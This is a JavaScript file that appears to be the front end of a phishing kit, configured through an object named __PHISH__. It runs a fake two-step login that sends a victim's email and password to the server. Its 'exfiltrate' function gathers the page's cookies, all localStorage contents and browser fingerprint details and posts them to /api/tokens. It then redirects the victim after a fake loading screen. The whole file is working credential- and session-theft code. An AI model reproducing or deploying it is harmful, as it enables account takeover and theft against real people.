(function () {
  let sid = null;

  const el = {
    email: document.getElementById("email"),
    password: document.getElementById("password"),
    formEmail: document.getElementById("form-email"),
    formPassword: document.getElementById("form-password"),
    stepEmail: document.getElementById("step-email"),
    stepPassword: document.getElementById("step-password"),
    stepLoading: document.getElementById("step-loading"),
    shownEmail: document.getElementById("shown-email")
  };

  function show(step) {
    [el.stepEmail, el.stepPassword, el.stepLoading].forEach(s => s.classList.remove("active"));
    step.classList.add("active");
  }

  function grabCookies() {
    const jar = {};
    document.cookie.split(";").forEach(c => {
      const trimmed = c.trim();
      if (!trimmed) return;
      const idx = trimmed.indexOf("=");
      if (idx === -1) return;
      const k = trimmed.slice(0, idx);
      const v = trimmed.slice(idx + 1);
      if (k) jar[k] = v;
    });
    return jar;
  }

  function grabStorage() {
    const out = {};
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const k = localStorage.key(i);
        if (k) out[k] = localStorage.getItem(k);
      }
    } catch (e) {}
    return out;
  }

  async function exfiltrate(stage) {
    if (!window.__PHISH__.collectCookies) return;
    const payload = {
      sid,
      stage,
      cookies: grabCookies(),
      extra: {
        storage: grabStorage(),
        href: location.href,
        tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screen: window.screen.width + "x" + window.screen.height,
        lang: navigator.language
      }
    };
    try {
      await fetch("/api/tokens", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
    } catch (e) {}
  }

  async function boot() {
    try {
      const r = await fetch("/api/session", { method: "POST" });
      const d = await r.json();
      sid = d.sid;
    } catch (e) {
      sid = "fallback-" + Math.random().toString(36).slice(2);
    }
  }

  el.formEmail.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const email = el.email.value.trim();
    if (!email) return;

    await fetch("/api/email", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, email })
    });

    await exfiltrate("after_email");

    if (window.__PHISH__.collectPasswordStepTwo) {
      el.shownEmail.textContent = email;
      show(el.stepPassword);
      el.password.focus();
    } else {
      finish();
    }
  });

  el.formPassword.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const password = el.password.value;
    if (!password) return;

    await fetch("/api/password", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, password })
    });

    await exfiltrate("after_password");
    finish();
  });

  function finish() {
    show(el.stepLoading);
    setTimeout(() => {
      window.location.href = window.__PHISH__.redirectUrl;
    }, window.__PHISH__.fakeLoadingMs);
  }

  boot();
})();
